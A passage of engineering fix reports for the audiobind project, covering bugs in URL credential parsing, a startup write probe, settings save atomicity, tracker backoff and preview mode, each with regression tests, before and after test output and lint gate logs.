  saved again, and one warning is logged. Read strictly, the host is `user` with port `p`. That is
  the same shape as the finding: credentials before a `/` cannot be told apart from a path. The
  brief says to reject malformed authorities, so this is what was implemented. If you would rather
  fall back to the environment default than to `""`, `_without_login` would need to drop the key
  instead of storing `""`.
- Not changed (display only, no credentials go anywhere): `redact_url` still masks up to the single
  `@`. So `http://nas/qbit@other.example` is shown as `http://***@other.example`. That hides too
  much and does not leak anything, but it shows the wrong host on the page.

# Previous pass — pass/wq-2026-12-17-support-2

## 2026-12-17-support-2 — HIGH — startup writability check can overwrite existing files

- **Status** Fixed. The required gate passed.
- **Target** `/opt/data/wt-wq-2026-12-17-support-2`, branch `pass/wq-2026-12-17-support-2`.
- **Commit** `2026-12-17-support-2: make startup writability probe safe`. The gate ran on code
  commit `f4322498e23ec8210bc31a0f8d3af6034dcb2deb`. The final commit includes this report.
- **What changed** `Config.preflight()` validates the library root's existence and the inequality
  of the resolved roots before `ensure_dirs()`. It uses `tempfile.NamedTemporaryFile` to create a
  random, exclusive output probe, writes `ok` and removes the probe on context exit. The previous
  writability error is preserved. The configuration documentation describes the startup check.

### Regression tests

`python3 -m unittest tests.test_config_preflight -v` exercises five cases in disposable directories.

- Existing `.audiobind-write-test` file survives.
- Existing symlink at that path and its target both survive.
- A missing library cannot be created accidentally by directory setup.
- A symlink resolving to the library root is rejected before directory creation or probe writes.
- A valid configuration creates the needed directories and removes the temporary probe.

Before the fix, four cases reproduced the defect. Actual output excerpts:

```
test_existing_file_is_preserved (tests.test_config_preflight.PreflightTests.test_existing_file_is_preserved) ... ERROR
test_existing_symlink_and_target_are_preserved (tests.test_config_preflight.PreflightTests.test_existing_symlink_and_target_are_preserved) ... FAIL
test_missing_library_is_rejected_before_creating_directories (tests.test_config_preflight.PreflightTests.test_missing_library_is_rejected_before_creating_directories) ... FAIL
test_same_resolved_root_is_rejected_before_writing (tests.test_config_preflight.PreflightTests.test_same_resolved_root_is_rejected_before_writing) ... ERROR
test_success_creates_directories_and_removes_probe (tests.test_config_preflight.PreflightTests.test_success_creates_directories_and_removes_probe) ... ok
AssertionError: b'ok' != b'original audio'
AssertionError: RuntimeError not raised
----------------------------------------------------------------------
Ran 5 tests in 0.024s

FAILED (failures=2, errors=2)
```

After the fix:

```
----------------------------------------------------------------------
Ran 5 tests in 0.018s

OK
```

### Gate

The environment used Python 3.14.9, FFmpeg/FFprobe 7.0.2-static, Node.js 24.19.0 and Ruff 0.17.8.
The pre-installed gate tools were unavailable on PATH, so disposable copies of FFmpeg, Node and Ruff
were prepared under `/tmp/audiobind-support-2.7swPh2`. Complete command logs are in that directory.

#### `python3 -m unittest discover -s tests -q`

Exit 0. `full-suite.log` ends with:

```
----------------------------------------------------------------------
Ran 4487 tests in 835.447s

OK
```

#### `python3 docs/verify-page.py`

The first attempt failed to bind port 8099 (`OSError: [Errno 98] Address already in use`).
After confirming the failure, the script ran with its supported `VERIFY_PORT=40255` setting against
its throwaway state. The successful run exited 0 and recorded 249 `ok` checks in `verify-page.log`.

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

#### `ruff check .`

Exit 1 due to existing lint findings. The final output in `ruff-after.log` is:

```
Found 1145 errors.
[*] 59 fixable with `--fix` (23 unsafe fixes available with `--fix --unsafe-fixes`).
```

Actual `ruff check . --statistics` output:

```
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	UP032	[*] str-format
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
   1	F841 	[ ] unused-variable
Found 1145 errors.
[*] 59 fixable with `--fix` (23 unsafe fixes available with `--fix --unsafe-fixes`).
```

The before/after JSON diagnostics match by file, rule and message. The E501 comparison also checks
the source text of each reported line against the parent commit. Actual comparison output:

```
Added lint findings: 0
Removed lint findings: 0
invalid-syntax: 0
E501 baseline: 1049
E501 current: 1049
Added E501 source lines: 0
Removed E501 source lines: 0
```

This meets the repository lint gate. Matching, tiering and unit selection were unaffected, so the
match bench was outside the required gate for this finding.

### Needs decision

None.

---

# Previous pass — pass/ab-drain-20261219-1

## 2026-12-19-web-1 — HIGH — saving settings wrote one row at a time, so a reader could pair a new tracker address with the old session cookie

- **Status:** fixed
- **Commit:** the single commit `2026-12-19-web-1: save settings in one transaction …` on
  `pass/ab-drain-20261219-1`. This file is part of that commit. The gate below ran on the code commit
  `934f88f`, and the final commit only adds this file to it.
- **What changed:** `_handle_settings` now commits the normal save, the `reset` branch and the `reset_keys`
  branch each with one `State.set_meta_many` call instead of a per-key `set_meta` loop, so a reader sees
  the whole old batch or the whole new batch.

### Code vs brief

The cited code matched the brief: the per-key loops were at `audiobind/web.py` 14669-14670, 14690-14691
and 14799-14800, and `State.set_meta` / `set_meta_many` were at `audiobind/state.py` 1112 / 1120. No drift.
The ordering after the write (set_effective, index reset, apply_manual_limits, tracker saved handling,
watcher settings_changed) and the responses are unchanged. No validation, message or UI copy changed.

### One deviation from the suggested test

The brief suggested patching `State.set_meta` with a blanket `side_effect=AssertionError`. That cannot
pass after the fix. A save that touches a tracker setting goes on to call `_tracker_settings_saved`,
then `watcher.reset_backoff`, which writes the tracker backoff status key (`META_BACKOFF`) through
`set_meta`. That key is a status record, not a setting. So the guard raises for any `setting_…` key
written through `set_meta` and passes other keys to the real method. The guard still covers what the
finding is about: no setting is written on its own.

New test: `tests/test_watcher_gui_settings.py`
`TestLiveEffect.test_a_multi_setting_save_is_one_write_and_never_calls_set_meta`. It covers 3 requests:

1. Save 5 settings, including `tracker_url=https://gui.example` and `tracker_session`. The test checks
   for a 200 answer, that every value reads back, and that `set_meta_many` received exactly one dict
   holding all 5 `setting_` keys.
2. `reset_keys` for `["tracker_url", "tracker_session"]`. Exactly one batch `{…: None, …: None}`, and
   other overrides are kept.
3. `reset`. Exactly one batch mapping every `GENERAL_SETTING_KEYS` entry to None, and the watcher's
   `qbit_category` override is kept.

The session sample is `GUI-SESSION-VALUE-A-0123456789`, not the brief's `GUI-SESSION-VALUE-A`, because
the session check rejects a 19-character value with a 400.

**The test fails before the fix:** with `audiobind/web.py` reverted to `5c9f92d` and the new test in place:

```
AssertionError: separate write of setting_scan_interval
ERROR: test_a_multi_setting_save_is_one_write_and_never_calls_set_meta (tests.test_watcher_gui_settings.TestLiveEffect.test_a_multi_setting_save_is_one_write_and_never_calls_set_meta)
Ran 1 test in 0.528s
FAILED (errors=1)
```

With the fix: `tests.test_watcher_gui_settings`, `Ran 30 tests in 15.924s`, `OK`.

## Gate (run on commit 934f88f)

### `python3 -m unittest discover -s tests -q`

```
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 4475 tests in 897.003s

OK
```

The log has 0 lines starting `ERROR:` or `FAIL:`. The backoff line is expected log output from a test.

### `python3 docs/verify-page.py`

Port 8099 was held by another process (`OSError: [Errno 98] Address already in use`), so the script ran
in-process via runpy with `VERIFY_PORT=8173`. Nothing else changed. 249 `ok` lines; the tail:

```
  ok   asset wizard.419e347e7625e315.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

### `ruff check .`

```
1049	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  21	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
   1	W292 	[*] missing-newline-at-end-of-file
   1	F841 	[ ] unused-variable
Found 1144 errors.
```

`invalid-syntax`: 0. The two changed files have 288 findings both at base `5c9f92d` and at `934f88f`,
so no E501 or any other finding was added. The one long line in a changed hunk area
(`web.py:14684`, the `reset_keys` check) is pre-existing and untouched.

The match bench was not run because matching, tiering and unit selection did not change.

---

_The previous pass's record (2026-12-17-support-1) is kept as committed in 5c9f92d._


---

## 2026-12-19-web-6 — Pasting the saved tracker cookie bypasses tracker backoff

**Fixed.** `audiobind/wizard.py` uses the existing watcher client whenever the supplied cookie is
blank or byte-identical to the effective saved cookie. Only a genuinely different cookie gets a
one-off client with the shared spacing and its own backoff. Both paths hold the originally captured
route's `checked()` context, including the check immediately after rate limiting. The one-off client
receives the typed cookie, and validation uses the saved route snapshot.
`docs/using.md` explains the wait for a Test of the saved cookie.

### Regression evidence

Two new HTTP endpoint tests in `tests/test_web_tracker_test.py` use fake tracker transports and
exercise the saved-cookie backoff and a route change during rate-limiter waiting for both saved
and new cookies. The saved fixture was lengthened to satisfy the session input validator. The
existing rejected-session proof test resets its backoff between independent cases so both can
exercise the rejection response.

Before the fix, the two new tests failed. The pasted saved cookie returned 200, `sent=True` and
`unsaved=False` during backoff, and both typed-cookie cases returned 200 after the simulated route
change. The regression run produced the following output.

```
AssertionError: 200 != 502 : {'ok': True, 'sent': True, 'unsaved': False, 'message': 'Signed in. The search answered with 2 results.'}
----------------------------------------------------------------------
Ran 2 tests in 3.566s

FAILED (failures=4)
```

With the fix, `python3 -m unittest tests.test_web_tracker_test tests.test_session_proof tests.test_wizard_step4 -q` passed.

```
----------------------------------------------------------------------
Ran 108 tests in 79.525s

OK
```

### Gate

Target `pass/wq-2026-12-19-web-6` in `/opt/data/wt-wq-2026-12-19-web-6`. Gate run after code
commit `43e6881`; the report-only amendment records its evidence in the same finding commit.

`python3 -m unittest discover -s tests -q` (exit 0)

```
----------------------------------------------------------------------
Ran 4676 tests in 1031.253s

OK
```

`python3 docs/verify-page.py` (exit 0 on the throwaway server; initial port 8099 was occupied,
so the script was run with `VERIFY_PORT=47711`). 249 `ok` lines. Final output follows.

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .` (Ruff 0.17.6, exit 1 for the existing baseline). The following is the actual `ruff check . --statistics` output.

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison of diagnostics by path, rule, message and source line against base `31b18e7`.

```
Baseline: 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

The match bench was not required because matching, tiering and unit selection did not change.

### Needs decision

None.

---

## 2026-12-20-core-12 — Enabling watcher preview mid-cycle does not prevent subsequent downloads

**Fixed.** The watcher reads the effective preview switch after each search, before both the ordinary
tracker download and the already-snatched torrent lookup. The tracker client checks the switch again
after the rate limiter waits, before counting or sending the download request. If preview is enabled
while a handoff is pending, the watcher closes the unsent handoff and records the normal preview
outcome without spending a credit or marking the row as an error. Cycles started in preview stay in
preview until they finish. `docs/acquisition.md` describes the switch's effect during a cycle.

### Regression evidence

Three new cases in `tests.test_watcher.TestDryRun` enable preview after the first of two downloads,
while the tracker rate limiter waits, and after a search for an already-snatched torrent. They check
the request count, preview result, wishlist state and, for normal downloads, the credit ledger and
pending handoffs. The tests use fake tracker transports and a fake download client.

`python3 -m unittest tests.test_watcher.TestDryRun -q` before the fix (exit 1), with these assertion failures:

```
AssertionError: Tuples differ: (2, 0) != (1, 1)
AssertionError: Tuples differ: (0, 0) != (0, 1)
AssertionError: Tuples differ: (1, 0, '') != (0, 1, '')
----------------------------------------------------------------------
Ran 5 tests in 0.103s

FAILED (failures=3)
```

After the fix (exit 0):

```
----------------------------------------------------------------------
Ran 5 tests in 0.089s

OK
```

### Gate

Target `pass/wq-2026-12-20-core-12` in `/opt/data/wt-wq-2026-12-20-core-12`. Gate run after code
commit `35587e6`; the report-only amendment records its evidence in the same finding commit.

`python3 -m unittest discover -s tests -q` (exit 0)

```
----------------------------------------------------------------------
Ran 4687 tests in 1084.818s

OK
```

The full suite's embedded match benchmark also reported `GATE: PASS`, with 0 decision changes,
0 regressions and 0 new wrong picks. A separate match bench run was unnecessary because matching,
tiering and unit selection did not change.

`python3 docs/verify-page.py` initially exited 1 with `OSError: [Errno 98] Address already in use`
on port 8099. The verifier was then run against a throwaway server using `VERIFY_PORT=33355` (exit 0).
249 `ok` lines. Final output follows.

```
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check .` (Ruff 0.17.4, exit 1 for the existing baseline). Actual `ruff check . --statistics` output:

```
1048	E501 	[ ] line-too-long
  26	I001 	[*] unsorted-imports
  20	F401 	[*] unused-import
  16	B905 	[ ] zip-without-explicit-strict
  15	UP031	[ ] printf-string-formatting
   4	F541 	[*] f-string-missing-placeholders
   2	UP032	[*] f-string
   2	B023 	[ ] function-uses-loop-variable
   2	W292 	[*] missing-newline-at-end-of-file
   2	UP037	[*] quoted-annotation
   2	F811 	[*] redefined-while-unused
   2	B007 	[ ] unused-loop-control-variable
   1	E741 	[ ] ambiguous-variable-name
Found 1142 errors.
[*] 58 fixable with `--fix` (22 unsafe fixes available with `--fix --unsafe-fixes`).
```

Comparison of diagnostics by path, rule, message and source line against base `cae6e43`:

```
Baseline: 1142 After: 1142
New diagnostics: 0 Removed diagnostics: 0
Invalid-syntax: 0
New E501: 0
```

All gates meet the repository's defined criteria. Raw gate logs are in `/tmp/wq-core-12-gate/`.

### Needs decision

None.
